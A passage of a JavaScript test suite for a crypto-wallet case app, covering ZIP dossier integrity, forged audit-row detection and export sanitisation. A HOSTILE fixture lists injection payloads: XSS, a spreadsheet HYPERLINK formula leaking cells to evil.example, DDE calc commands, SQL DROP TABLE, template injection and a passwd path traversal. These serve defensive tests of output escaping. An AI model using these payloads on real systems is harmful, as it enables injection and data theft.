  assert.equal(createHash('sha256').update(bytes).digest('hex'), JSON.parse(db.journal.at(-1).detail).archiveSha256);
});

test('an entry whose packed bytes hold a ZIP local header signature is packed again until none is left, or the package is refused (review F1)', async () => {
  const { deflateSync, unzipSync } = require('fflate');
  // 1 MiB of letters (mulberry32, seed 2436): deflated at any level they hold PK\x03\x04 at byte 880,158, stored never.
  const generated = (seed, mask, base) => {
    const bytes = Buffer.alloc(1 << 20);
    for (let i = 0, s = seed; i < bytes.length; i++) {
      s = (s + 0x6d2b79f5) >>> 0;
      let t = Math.imul(s ^ (s >>> 15), s | 1);
      t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
      bytes[i] = base + (((t ^ (t >>> 14)) >>> 0) & mask);
    }
    return bytes;
  };
  const signature = Buffer.from([0x50, 0x4b, 3, 4]);
  const letters = generated(2436, 0x7f, 0x20);
  assert.deepEqual([6, 9].map(level => Buffer.from(deflateSync(letters, { level })).indexOf(signature)), [880158, 880158]);
  assert.equal(letters.indexOf(signature), -1);
  let pdf = letters;
  const renderer = { ...await import('@react-pdf/renderer'), renderToBuffer: async () => pdf };
  // The verifier expects the owner's ID as the database keeps it.
  const owner = '0f8fad5b-d9cb-469f-a165-70867728950e';
  const db = mockDatabase();
  const app = loadApp(db, { renderer });
  assert.equal((await send(app.collection.POST, { method: 'POST', owner, body: { id, title: 'Stray signature' } })).status, 201);
  const download = () => app.dossier.POST(new Request('https://wallet.example/api/cases/' + id + '/dossier?version=1&format=zip&lang=en',
    { method: 'POST', headers: { authorization: owner } }), { params: Promise.resolve({ id }) });
  const response = await download();
  assert.equal(response.status, 200);
  const bytes = Buffer.from(await response.arrayBuffer());
  const methods = {};
  for (let at = bytes.readUInt32LE(bytes.length - 6), end = bytes.length - 22; at < end; at += 46 + bytes.readUInt16LE(at + 28)) {
    methods[bytes.toString('latin1', at + 46, at + 46 + bytes.readUInt16LE(at + 28))] = bytes.readUInt16LE(at + 10);
  }
  assert.deepEqual([methods['dossier.pdf'], methods['dossier.json']], [0, 8], 'the PDF is stored, the rest still deflated');
  assert.ok(unzipSync(bytes)['dossier.pdf'].every((byte, i) => byte === letters[i]));
  const lines = await offlineVerifier()(bytes, response.headers.get('x-manifest-sha256'));
  assert.match(lines[0], /Integrity matches/);
  // Bytes that hold the signature themselves keep it at every level: no package, and no export row.
  pdf = Buffer.concat([generated(7, 0xff, 0).subarray(0, 40000), signature, generated(8, 0xff, 0).subarray(0, 40000)]);
  const rows = db.journal.length;
  const refused = await download();
  assert.equal(refused.status, 409);
  assert.deepEqual(await refused.json(), { error: 'package_layout' });
  assert.equal(db.journal.length, rows);
});

test('an old version still opens; its schema 4 ZIP verifies offline with the decision, says which rows are tied to the head, and a crafted one is refused (core 15, review F2)', async () => {
  const { createHash } = require('node:crypto');
  const { unzipSync, zipSync } = require('fflate');
  const sha = bytes => createHash('sha256').update(bytes).digest('hex');
  // The verifier expects the owner's ID as the database keeps it.
  const owner = '0f8fad5b-d9cb-469f-a165-70867728950e';
  const other = 'c4bd34cd-cd40-4507-973c-4f21adaf888c';
  const db = mockDatabase();
  const app = loadApp(db, { renderer: await import('@react-pdf/renderer') });
  const reason = 'Funds reached a sanctioned service in two hops';
  const download = version => app.dossier.POST(new Request('https://wallet.example/api/cases/' + id + '/dossier?version=' + version + '&format=zip&lang=en',
    { method: 'POST', headers: { authorization: owner } }), { params: Promise.resolve({ id }) });
  assert.equal((await send(app.collection.POST, { method: 'POST', owner, body: { id, title: 'Reviewed earlier' } })).status, 201);
  assert.equal((await send(app.detail.PUT, { method: 'PUT', owner, body: { baseVersion: 1, title: 'Reviewed earlier', notes: 'Checked twice',
    addresses: [tron, btc], positions: { ['a:' + btc]: { x: 120, y: -80 } } } })).status, 200);
  // Rows 3 and 4 belong to another case: rows 1 and 2 of this case are then not tied to the head by links.
  assert.equal((await send(app.collection.POST, { method: 'POST', owner, body: { id: other, title: 'Another case' } })).status, 201);
  await db.storageClient().rpc('commit_wallet_case', { p_owner: owner, p_case: other, p_base: 1, p_document: { title: 'Another case', notes: 'Later',
    addresses: [], positions: {} } });
  const reviewed = (await (await send(app.detail.GET, { owner })).json()).document;
  await db.storageClient().rpc('commit_wallet_case', { p_owner: owner, p_case: id, p_base: 2, p_document: { ...reviewed,
    conclusion: { id: checkId, text: 'Deposit address of the service.', savedAt: stamp, savedInVersion: 3, evidenceVersion: 2, citations: [] } } });
  assert.equal((await send(app.lifecycle.POST, { method: 'POST', owner, body: { action: 'close', rev: 0, disposition: 'suspicion', reason } })).status, 200);
  assert.deepEqual(db.journal.map(row => [row.seq, row.object_id === id, row.action]), [[1, true, 'case.version'], [2, true, 'case.version'],
    [3, false, 'case.version'], [4, false, 'case.version'], [5, true, 'case.version'], [6, true, 'case.close']]);
  const stored = structuredClone(db.versions.find(row => row.case_id === id && row.version === 2).document);
  const opened = await (await send(app.detail.GET, { owner, version: 2 })).json();
  assert.deepEqual([opened.version, opened.document], [2, stored]);
  const check = offlineVerifier();
  // Version 2: rows 1, 2, 5 and 6 of the case, head 6; version 3 adds the export row 7 of the first download as its head.
  for (const [version, saved, tie, head, count] of [[2, 2, 'checked only against the manifest', 6, 4], [3, 5, 'tied to the head', 7, 5]]) {
    const response = await download(version);
    assert.equal(response.status, 200);
    const lines = await check(Buffer.from(await response.arrayBuffer()), response.headers.get('x-manifest-sha256'));
    const at = line => assert.ok(lines.includes(line), lines.join('\n') + '\n---\n' + line);
    assert.match(lines[0], /Integrity matches/);
    at(`The version text matches its sum in journal row ${saved} · ${tie}`);
    at('The case decision matches journal row 6 · suspicion · approved by the author · tied to the head');
    at(`Journal rows of the case: ${count}. Tied by their links to the head (row ${head} · ${db.journal[head - 1].hash}): rows 5–${head}; `
      + 'the other 2 are each checked on their own only.');
    at('The full anchor is the manifest SHA-256 from Nexus; the journal row of the export holds it too. The owner checks the head on the '
      + 'Journal page: «Check a recorded head».');
  }
  // Crafted packages: each file and the manifest stay consistent, so only the proof of schema 4 can catch the change.
  const response = await download(3);
  const genuine = response.headers.get('x-manifest-sha256');
  const files = unzipSync(Buffer.from(await response.arrayBuffer()));
  const text = name => Buffer.from(files[name]).toString();
  const repack = (changes, manifestChanges = {}) => {
    const next = { ...files, ...Object.fromEntries(Object.entries(changes).map(([name, value]) => [name, Buffer.from(value)])) };
    const manifest = { ...JSON.parse(text('manifest.json')), ...manifestChanges };
    manifest.files = manifest.files.map(entry => ({ ...entry, size: next[entry.name].length, sha256: sha(next[entry.name]) }));
    next['manifest.json'] = Buffer.from(JSON.stringify(manifest) + '\n');
    return { bytes: zipSync(next), hash: sha(next['manifest.json']) };
  };
  const refused = async ({ bytes, hash }, pattern) => assert.rejects(check(bytes, hash), pattern);
  const version = text('version.json').replace('Checked twice', 'Checked twicE');
  await refused(repack({ 'version.json': version }), /version\.json differs from the version sum/);
  await refused(repack({ 'version.json': version }, { versionSha256: sha(version) }), /do not match/);
  const audit = JSON.parse(text('audit.json'));
  const closeAt = audit.rows.findIndex(row => row.action === 'case.close');
  const rewrite = (index, change) => JSON.stringify({ ...audit, rows: audit.rows.map((row, at) => at === index ? change(row) : row) });
  const softer = row => ({ ...row, detail: row.detail.replace('"approval": "self", ', '') });
  await refused(repack({ 'audit.json': rewrite(closeAt, softer) }), /do not match/);
  await refused(repack({ 'audit.json': rewrite(closeAt, row => ({ ...softer(row), detail_sha256: sha(softer(row).detail) })) }), /do not match/);
  // The row rewritten with its own hash: the next row's link to it breaks.
  await refused(repack({ 'audit.json': rewrite(closeAt, row => {
    const next = { ...softer(row), detail_sha256: sha(softer(row).detail) };
    return { ...next, hash: auditHash(next, owner) };
  }) }), /do not match/);
  // Without the head row, or with the decision of the dossier changed or without its row number, the package does not verify.
  await refused(repack({ 'audit.json': JSON.stringify({ ...audit, rows: audit.rows.slice(0, -1) }) }), /do not match/);
  const dossier = JSON.parse(text('dossier.json'));
  await refused(repack({ 'dossier.json': JSON.stringify({ ...dossier, decision: { ...dossier.decision, reason: 'Another reason of the decision' } }) }), /do not match/);
  await refused(repack({ 'dossier.json': JSON.stringify({ ...dossier, decision: { ...dossier.decision, seq: undefined } }) }), /do not match/);
  // A decision row made up in the free slot 3, linked to row 2: it checks on its own, and the verifier says it is not
  // tied to the head. Only the manifest sum from Nexus refuses it.
  const madeUp = { ...audit.rows[closeAt], seq: 3, prev_hash: audit.rows[1].hash,
    detail: audit.rows[closeAt].detail.replace(reason, 'A reason the owner never wrote') };
  madeUp.detail_sha256 = sha(madeUp.detail);
  madeUp.hash = auditHash(madeUp, owner);
  const forged = repack({ 'audit.json': JSON.stringify({ ...audit, rows: [...audit.rows.slice(0, 2), madeUp, ...audit.rows.slice(2)] }),
    'dossier.json': JSON.stringify({ ...dossier, decision: { ...dossier.decision, seq: 3, reason: 'A reason the owner never wrote' } }) });
  const lines = await check(forged.bytes);
  assert.ok(lines.includes('The case decision matches journal row 3 · suspicion · approved by the author · checked only against the manifest'), lines.join('\n'));
  await refused({ bytes: forged.bytes, hash: genuine }, /checksum/);
  // A wholly recomputed package is consistent in itself; the manifest sum from the workspace refuses it.
  const crafted = repack({ 'version.json': version }, { versionSha256: sha(version) });
  await refused({ bytes: crafted.bytes, hash: genuine }, /checksum/);
});

// Strings someone could put into a public list's entry name, the title of an own task or a reason (core test 11, C-15, C-16).
const HOSTILE = [
  '<script>alert("x")</script>',
  '<img src=x onerror=alert(1)>',
  '=HYPERLINK("https://evil.example/?q="&A1;"Нажмите")',
  '+cmd|\' /C calc\'!A0',
  '-2+3+cmd|\' /C calc\'!A0',
  '@SUM(1+1)*cmd|\' /C calc\'!A0',
  '"; DROP TABLE core_tasks; --',
  "{{constructor.constructor('alert(1)')()}} ${7*7}",
  '[ссылка](javascript:alert(1)) &amp; &lt;b&gt;',
  '../../../etc/passwd',
];
/** A reason of 20 characters or more: the string itself, padded at its end. */
const reasonOf = text => text.padEnd(20, '.');
/** A row of core_tasks as the fixture keeps it, with the reason of its last close or reopen. */
const taskFixture = patch => ({ id: crypto.randomUUID(), owner_id: 'alice', kind: 'todo', source: null, origin_ref: null, title: 'Задача', state: 'open',
  priority: 'normal', due_at: null, case_id: null, disposition: null, prior_task_id: null, repeat: false, signal_count: 0, max_severity: null,
  capped_count: 0, rev: 0, created_at: stamp, updated_at: stamp, reason: null, ...patch });
/** The envelope of a radar signal about the fixture's TRON address (contract §6, version 1). */
const radarEnvelope = (reportId, facts) => ({ v: 1, source: 'monitor', sourceRef: { kind: 'report', id: reportId, sha256: 'e'.repeat(64) },
  kind: 'wallet.listed', rule: { code: 'monitor.list', version: 1 }, severity: 'high', dataKind: 'public', subjects: ['wallet:tron:' + tron],
  occurredAt: null, detectedAt: stamp, coverage: { state: 'complete', notes: [] }, dedupeKey: `monitor:tron:${tron}:${'f'.repeat(64)}`,
  groupKey: 'wallet:tron:' + tron, facts });
/** Every text of an XLSX workbook, entities decoded; and whether any of its sheets holds a formula. */
function workbookTexts(bytes) {
  const { unzipSync: unzipExcel } = require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }));
  const files = Object.entries(unzipExcel(bytes)).map(([name, file]) => [name, Buffer.from(file).toString()]);
  const decode = text => text.replace(/&(lt|gt|quot|apos|amp|#x?[0-9a-f]+);/gi, (_, entity) => ({ lt: '<', gt: '>', quot: '"', apos: "'", amp: '&' })[entity]
    ?? String.fromCodePoint(entity[1].toLowerCase() === 'x' ? parseInt(entity.slice(2), 16) : Number(entity.slice(1))));
  const texts = files.flatMap(([, xml]) => [...xml.matchAll(/<t(?:\s[^>]*)?>([\s\S]*?)<\/t>/g)].map(match => decode(match[1])));
  return { texts, formulas: files.some(([name, xml]) => name.startsWith('xl/worksheets/') && /<f[\s>]/.test(xml)) };
}
/** A CSV cell as a spreadsheet must see it: a leading formula sign is neutralised with an apostrophe. */
const csvNeutral = text => /^[\s﻿]*[=+\-@]|^[\t\r\n]/.test(text) ? `'${text}` : text;
const htmlText = text => text.replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('>', '&gt;').replaceAll('"', '&quot;').replaceAll("'", '&#x27;');

test('core 15 (C2): the signals a version cites verify offline by their own sums; a changed body or a dossier listing other signals is refused', async () => {
  const { createHash } = require('node:crypto');
  const { unzipSync, zipSync } = require('fflate');
  const sha = bytes => createHash('sha256').update(bytes).digest('hex');
  const owner = '0f8fad5b-d9cb-469f-a165-70867728950e';
  const db = mockDatabase();
  const app = loadApp(db, { renderer: await import('@react-pdf/renderer') });
  const envelope = radarEnvelope('0f8b1a52-3c1e-4d47-9a52-6f0e0c1d2e3f', { level: 'high', score: 90,
    reasons: [{ kind: 'list', code: 'OFAC_SDN_MATCH', name: 'Public entry' }, { kind: 'score', reference: 40, score: 90 }] });
  const body = JSON.stringify(envelope);
  const signal = { id: '7d1e5f0a-2b3c-4d5e-8f90-a1b2c3d4e5f6', receivedAt: stamp, sha256: sha256(body), body };
  const later = { ...signal, id: '7d1e5f0a-2b3c-4d5e-8f90-a1b2c3d4e5f7', body: body.replace('"score":90', '"score":95') };
  later.sha256 = sha256(later.body);
  const document = { title: 'From a task', notes: '', positions: {}, addresses: [{ chain: 'tron', address: tron }], snapshots: [], signals: [signal, later] };
  await db.storageClient().rpc('commit_wallet_case', { p_owner: owner, p_case: id, p_base: 0, p_document: document });
  // A version whose stored sum of a signal is not the sum of its body (a damaged text) does not verify, though its own sum matches.
  await db.storageClient().rpc('commit_wallet_case', { p_owner: owner, p_case: id, p_base: 1, p_document: { ...document,
    signals: [signal, { ...later, sha256: signal.sha256 }] } });
  const download = version => app.dossier.POST(new Request(`https://wallet.example/api/cases/${id}/dossier?version=${version}&format=zip&lang=en`,
    { method: 'POST', headers: { authorization: owner } }), { params: Promise.resolve({ id }) });
  const check = offlineVerifier();
  const response = await download(1);
  assert.equal(response.status, 200);
  const genuine = response.headers.get('x-manifest-sha256');
  const zip = Buffer.from(await response.arrayBuffer());
  const lines = await check(zip, genuine);
  assert.ok(lines.includes('Signals in the version · 2. Each sum matches its text.'), lines.join('\n'));
  const damaged = await download(2);
  await assert.rejects(check(Buffer.from(await damaged.arrayBuffer()), damaged.headers.get('x-manifest-sha256')), /do not match/);
  // The dossier lists the signals of the version; one changed, dropped or added there is refused even with a consistent manifest.
  const files = unzipSync(zip);
  const text = name => Buffer.from(files[name]).toString();
  const repack = changes => {
    const next = { ...files, ...Object.fromEntries(Object.entries(changes).map(([name, value]) => [name, Buffer.from(value)])) };
    const manifest = JSON.parse(text('manifest.json'));
    manifest.files = manifest.files.map(entry => ({ ...entry, size: next[entry.name].length, sha256: sha(next[entry.name]) }));
    next['manifest.json'] = Buffer.from(JSON.stringify(manifest) + '\n');
    return zipSync(next);
  };
  const dossier = JSON.parse(text('dossier.json'));
  const changed = body.replace('Public entry', 'Another entry');
  for (const signals of [[{ ...dossier.signals[0], body: changed }, dossier.signals[1]], [{ ...dossier.signals[0], body: changed, sha256: sha256(changed) }, dossier.signals[1]],
    dossier.signals.slice(1), [...dossier.signals, { ...dossier.signals[0], id: crypto.randomUUID() }]]) {
    await assert.rejects(check(repack({ 'dossier.json': JSON.stringify({ ...dossier, signals }) })), /do not match/);
  }
  // Repacked unchanged, the package still verifies with its signals.
  assert.ok((await check(repack({}))).includes('Signals in the version · 2. Each sum matches its text.'));
});

test('a case closed as «suspicion» shows the code, its list, «одобрено автором» and the reason in every export (core 7)', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: value => documents.push(value) });
  const { unzipSync } = require('fflate');
  const reason = 'Средства дошли до санкционного сервиса за два перехода';
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 0, p_document: { title: 'Decision', notes: '', positions: {},
    addresses: [{ chain: 'tron', address: tron }], snapshots: [],
    conclusion: { id: checkId, text: 'Кошелёк — депозитный адрес сервиса.', savedAt: stamp, savedInVersion: 1, evidenceVersion: 1, citations: [] } } });
  assert.equal((await send(app.lifecycle.POST, { method: 'POST', body: { action: 'close', rev: 0, disposition: 'suspicion', reason } })).status, 200);
  const close = db.journal.at(-1);
  assert.deepEqual(JSON.parse(close.detail), { version: 1, rev: 1, from: 'in_work', to: 'closed', disposition: 'suspicion', codes: 2, approval: 'self', reason });
  const get = (format, lang = 'ru') => app.dossier[format === 'zip' ? 'POST' : 'GET'](new Request(
    `https://wallet.example/api/cases/${id}/dossier?version=1&lang=${lang}&format=${format}`,
    { method: format === 'zip' ? 'POST' : 'GET', headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  const decision = { status: 'closed', archived: false, priority: 'normal', dueAt: null, disposition: 'suspicion', codeList: 2, approval: 'self',
    reason, decidedAt: close.at, seq: close.seq };
  const printed = ['Закрыт', 'Обоснованное подозрение (suspicion, список кодов 2)', 'одобрено автором', reason, `строка журнала ${close.seq}`];
  assert.deepEqual((await (await get('json')).json()).decision, decision);
  const [row] = app.csvCells(await (await get('csv')).text()).filter(cells => cells[2] === 'case_decision');
  for (const value of printed) assert.ok(row[12].includes(value), value);
  assert.deepEqual(JSON.parse(row[13]), decision);
  assert.equal((await get('pdf')).status, 200);
  const pdf = pdfText(documents.at(-1)).replace(/\s+/g, ' ');
  for (const value of ['Решение по кейсу', ...printed]) assert.ok(pdf.includes(value), value);
  const { unzipSync: unzipExcel } = require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }));
  const worksheets = Object.values(unzipExcel(new Uint8Array(await (await get('xlsx')).arrayBuffer()))).map(xml => Buffer.from(xml).toString()).join('');
  for (const value of printed) assert.ok(worksheets.includes(value), value);
  const files = unzipSync(new Uint8Array(await (await get('zip')).arrayBuffer()));
  assert.deepEqual(JSON.parse(Buffer.from(files['dossier.json'])).decision, decision);
  assert.ok(Buffer.from(files['dossier.csv']).toString().includes('одобрено автором'));
  const packed = JSON.parse(Buffer.from(files['audit.json'])).rows.find(item => item.seq === close.seq);
  assert.deepEqual(JSON.parse(packed.detail).approval, 'self');
  assert.match(pdfText(documents.at(-1)), /одобрено автором/, 'the PDF inside the package too');
  // English labels; a code other than the two suspicion codes carries no approval.
  const english = app.csvCells(await (await get('csv', 'en')).text()).find(cells => cells[2] === 'case_decision');
  for (const value of ['Reasonable suspicion (suspicion, code list 2)', 'approved by the author']) assert.ok(english[12].includes(value), value);
  assert.equal((await send(app.lifecycle.POST, { method: 'POST', body: { action: 'reopen', rev: 1, reason, priority: 'low' } })).status, 200);
  const reopened = (await (await get('json')).json()).decision;
  assert.deepEqual([reopened.status, reopened.priority, reopened.disposition, reopened.approval], ['in_work', 'low', undefined, undefined]);
  assert.equal((await send(app.lifecycle.POST, { method: 'POST', body: { action: 'close', rev: 2, disposition: 'insufficient_data', reason } })).status, 200);
  const plain = (await (await get('json')).json()).decision;
  assert.deepEqual([plain.disposition, plain.approval, plain.codeList], ['insufficient_data', undefined, 2]);
  assert.ok(!app.csvCells(await (await get('csv')).text()).find(cells => cells[2] === 'case_decision')[12].includes('одобрено автором'));
});

test('a copy names no other case in any export: rows say «из исходного кейса» only (owner, 2026-12-17)', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: value => documents.push(value) });
  const { unzipSync } = require('fflate');
  const source = crypto.randomUUID(), txId = 'c'.repeat(64);
  // A copy saved before 17.12, written past commitCase as it was: it names its source three times.
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 0, p_document: { title: 'Copy', notes: '', positions: {},
    addresses: [{ chain: 'tron', address: tron }], snapshots: [], importedFrom: { caseId: source, version: 3 },
    transferDecisions: [{ txId, eventIndex: 0, mode: 'follow_up', note: 'Copied decision', savedAt: stamp, version: 2, sourceCaseId: source }],
    receiptReviews: [{ id: checkId, runId: checkId, version: 3, checkedAt: stamp, results: [{ txId, status: 'deferred' }], sourceCaseId: source }] } });
  const get = format => app.dossier[format === 'zip' ? 'POST' : 'GET'](new Request(
    `https://wallet.example/api/cases/${id}/dossier?version=1&lang=ru&format=${format}`,
    { method: format === 'zip' ? 'POST' : 'GET', headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  const json = await (await get('json')).json();
  assert.equal(json.importedFrom, undefined);
  assert.deepEqual([json.transferDecisions[0].copied, json.receiptReviews[0].copied], [true, true]);
  const csv = await (await get('csv')).text();
  assert.match(app.csvCells(csv).find(cells => cells[2] === 'transfer_decision')[13], /"copied":true/);
  assert.equal((await get('pdf')).status, 200);
  const pdf = pdfText(documents.at(-1)).replace(/\s+/g, ' ');
  assert.ok(pdf.includes('из исходного кейса'));
  const { unzipSync: unzipExcel } = require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }));
  const sheets = Object.values(unzipExcel(new Uint8Array(await (await get('xlsx')).arrayBuffer()))).map(xml => Buffer.from(xml).toString()).join('');
  assert.ok(sheets.includes('Из исходного кейса'));
  const files = unzipSync(new Uint8Array(await (await get('zip')).arrayBuffer()));
  for (const [format, text] of [['json', JSON.stringify(json)], ['csv', csv], ['pdf', pdf], ['xlsx', sheets],
    ...Object.entries(files).filter(([name]) => name !== 'version.json' && name !== 'dossier.pdf').map(([name, bytes]) => [name, Buffer.from(bytes).toString()])]) {
    assert.ok(!text.includes(source), format);
  }
  // The saved text of that older version stays as it was; its next save drops the number (withoutCopySource).
  assert.ok(Buffer.from(files['version.json']).toString().includes(source));
});

test('traps in the owner\'s personal lists and their labels and notes reach no export format (core 16)', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: value => documents.push(value) });
  const { unzipSync } = require('fflate');
  // Personal list entries for both addresses of the case: label, note (reason), source and category hold the traps.
  for (const [chain, address] of [['tron', tron], ['bitcoin', btc], ['tron', party]]) {
    db.personalLabels.push({ id: checkId, owner_id: 'alice', chain, address, active: true, category: 'TRAP-CATEGORY', label: 'TRAP-LABEL',
      reason: 'TRAP-NOTE', source: 'https://trap.example/TRAP-SOURCE', list_name: 'TRAP-LIST', updated_at: stamp });
  }
  const snapshot = { id: checkId, chain: 'tron', address: tron, checkedAt: stamp, graph: { nodes: [{ id: 'a:' + tron, address: tron, kind: 'address' }], edges: [],
    width: 500, height: 400 } };
  const deepCheck = { id: '09c5a541-e0ed-4b0c-806a-edbd63ddc893', address: tron, chain: 'tron', generatedAt: stamp, complete: true, score: 0,
    verdict: 'clean', flags: [], counterparties: [{ address: party, inUsdt: 1, outUsdt: 0, flags: [] }],
    evidence: [{ txId: 'd'.repeat(64), from: [party], to: [tron], amount: 1, asset: 'USDT', attribution: 'direct', direction: 'incoming',
      timestamp: Date.parse(stamp), eventIndex: 0 }] };
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 0, p_document: { title: 'Clean case', notes: 'Case note',
    positions: {}, addresses: [{ chain: 'tron', address: tron }, { chain: 'bitcoin', address: btc }], snapshots: [snapshot], deepChecks: [deepCheck] } });
  const get = (format, lang) => app.dossier[format === 'zip' ? 'POST' : 'GET'](new Request(
    `https://wallet.example/api/cases/${id}/dossier?version=1&lang=${lang}&format=${format}`,
    { method: format === 'zip' ? 'POST' : 'GET', headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  const texts = async (format, lang) => {
    const response = await get(format, lang);
    assert.equal(response.status, 200, `${format} ${lang}`);
    const bytes = new Uint8Array(await response.arrayBuffer());
    if (format === 'pdf') return [Buffer.from(bytes).toString('latin1'), pdfText(documents.at(-1))];
    if (format === 'zip') return [...Object.values(unzipSync(bytes)).map(file => Buffer.from(file).toString()), pdfText(documents.at(-1))];
    if (format === 'xlsx') {
      const { unzipSync: unzipExcel } = require(require.resolve('fflate', { paths: [require.resolve('write-excel-file/node')] }));
      return Object.values(unzipExcel(bytes)).map(file => Buffer.from(file).toString());
    }
    return [Buffer.from(bytes).toString()];
  };
  for (const lang of ['ru', 'en']) {
    for (const format of ['json', 'csv', 'xlsx', 'pdf', 'zip']) {
      for (const text of await texts(format, lang)) assert.doesNotMatch(text, /TRAP/, `${format} ${lang}`);
    }
  }
  // A version older than C1 with personal matches in a deep check (the database refuses new ones, WC422): its exact text is
  // not packed, and the other formats list only their own fields.
  db.versions[0].document.deepChecks[0].personalMatches = [{ listId: 'TRAP-LIST', address: party, label: 'TRAP-LABEL', category: 'TRAP-CATEGORY', reason: 'TRAP-NOTE' }];
  db.versions[0].sha256 = sha256(jsonbText(db.versions[0].document));
  const packed = await get('zip', 'en');
  assert.equal(packed.status, 409);
  assert.deepEqual(await packed.json(), { error: 'case_personal_data' });
  for (const format of ['json', 'csv', 'xlsx', 'pdf']) {
    for (const text of await texts(format, 'en')) assert.doesNotMatch(text, /TRAP/, `${format} of the older version`);
  }
});

test('core 11 (C2): hostile strings as signal facts, an own task title and a reason stay literal text on the page and in PDF, CSV, XLSX and ZIP', async () => {
  const renderer = await import('@react-pdf/renderer');
  const documents = [];
  const db = mockDatabase();
  const app = loadApp(db, { renderer, onDossierDocument: value => documents.push(value) });
  const { unzipSync } = require('fflate');
  const { createElement } = require('react');
  const { renderToStaticMarkup } = require('react-dom/server');
  const reportId = '0f8b1a52-3c1e-4d47-9a52-6f0e0c1d2e3f';
  const envelope = radarEnvelope(reportId, { level: 'high', score: 90, reasons: HOSTILE.map(name => ({ kind: 'list', code: 'OFAC_SDN_MATCH', name })) });
  const body = JSON.stringify(envelope);
  const signal = { id: '7d1e5f0a-2b3c-4d5e-8f90-a1b2c3d4e5f6', receivedAt: stamp, sha256: sha256(body), body };
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 0, p_document: { title: 'Hostile', notes: '', positions: {},
    addresses: [{ chain: 'tron', address: tron }], snapshots: [], signals: [signal] } });
  HOSTILE.forEach((title, index) => db.tasks.push(taskFixture({ case_id: id, title, state: 'done', disposition: 'explained', reason: reasonOf(title),
    created_at: new Date(Date.parse(stamp) + index * 1000).toISOString() })));
  const get = (format, lang) => app.dossier[format === 'zip' ? 'POST' : 'GET'](new Request(
    `https://wallet.example/api/cases/${id}/dossier?version=1&lang=${lang}&format=${format}`,
    { method: format === 'zip' ? 'POST' : 'GET', headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  for (const lang of ['ru', 'en']) {
    const ru = lang === 'ru';
    const facts = HOSTILE.map(name => `${ru ? 'Новое совпадение со списком · адрес в списке OFAC' : 'New list match · the address is on the OFAC list'} · ${name}`);
    const reasons = HOSTILE.map(reasonOf);
    // The page: the facts of the signal, the title in the list and the reason in the task journal are text, never markup.
    const screen = app.load('programs/relay/inbox/TaskScreen');
    const shown = app.load('core/signals/model').readSignal({ id: signal.id, received_at: stamp, body, sha256: signal.sha256 });
    const html = renderToStaticMarkup(createElement('main', null,
      createElement('ol', null, createElement(screen.SignalFacts, { signal: shown, lang })),
      createElement('ul', null, db.tasks.map(row => createElement(app.load('core/tasks/TaskList').TaskRow, { key: row.id, task: taskOf(row), lang }))),
      createElement(screen.TaskJournalRows, { lang, rows: db.tasks.flatMap((task, index) => [
        { seq: 3 * index + 1, at: stamp, actor_kind: 'owner', action: 'task.open', detail: JSON.stringify({ kind: 'todo', title: task.title, priority: 'normal' }) },
        { seq: 3 * index + 2, at: stamp, actor_kind: 'owner', action: 'task.comment', detail: JSON.stringify({ text: task.title }) },
        { seq: 3 * index + 3, at: stamp, actor_kind: 'owner', action: 'task.close', detail: JSON.stringify({ rev: 1, from: 'open', to: 'done',
          disposition: 'explained', reason: task.reason }) }]) })));
    for (const [index, title] of HOSTILE.entries()) {
      for (const text of [facts[index], title, `${ru ? 'Название' : 'Title'}: ${title}`, `${ru ? 'Причина' : 'Reason'}: ${reasons[index]}`]) {
        assert.ok(html.includes(htmlText(text)), `page ${lang}: ${text}`);
      }
    }
    assert.doesNotMatch(html, /<script|<img|href="javascript:|onerror=alert\(1\)>/i, `page ${lang}`);
    // JSON keeps the exact strings.
    const json = await (await get('json', lang)).json();
    assert.deepEqual(json.tasks.map(task => [task.title, task.reason]), HOSTILE.map((title, index) => [title, reasons[index]]));
    assert.deepEqual(json.signals.map(item => [item.body, item.sha256]), [[body, signal.sha256]]);
    // CSV: each string in a cell of its own, exactly as written; a leading formula sign gets an apostrophe.
    const checkCsv = text => {
      const rows = app.csvCells(text);
      assert.deepEqual(rows.filter(row => row[2] === 'task').map(row => row[12]), HOSTILE.map(csvNeutral), `CSV titles ${lang}`);
      assert.deepEqual(rows.filter(row => row[2] === 'task_reason').map(row => row[13]), reasons.map(csvNeutral), `CSV reasons ${lang}`);
      assert.deepEqual(rows.filter(row => row[2] === 'signal_fact').map(row => row[13]).slice(1), facts, `CSV facts ${lang}`);
      for (const row of rows.filter(row => ['task', 'task_reason', 'signal', 'signal_fact'].includes(row[2]))) {
        for (const cell of row) assert.doesNotMatch(cell, /^[\s﻿]*[=+\-@]/, `CSV ${lang}: a formula sign leads «${cell}»`);
      }
    };
    checkCsv(await (await get('csv', lang)).text());
    // XLSX: text cells with the exact strings; no formula anywhere.
    const workbook = workbookTexts(new Uint8Array(await (await get('xlsx', lang)).arrayBuffer()));
    assert.equal(workbook.formulas, false, `XLSX ${lang}`);
    for (const text of [...HOSTILE, ...reasons]) assert.ok(workbook.texts.includes(text), `XLSX ${lang}: ${text}`);
    const factsCell = workbook.texts.find(text => text.startsWith(ru ? 'Уровень после проверки' : 'Level after the check'));
    for (const fact of facts) assert.ok(factsCell.split('\n').includes(fact), `XLSX facts ${lang}: ${fact}`);
    // PDF: the same strings as text.
    assert.equal((await get('pdf', lang)).status, 200);
    const pdf = pdfText(documents.at(-1));
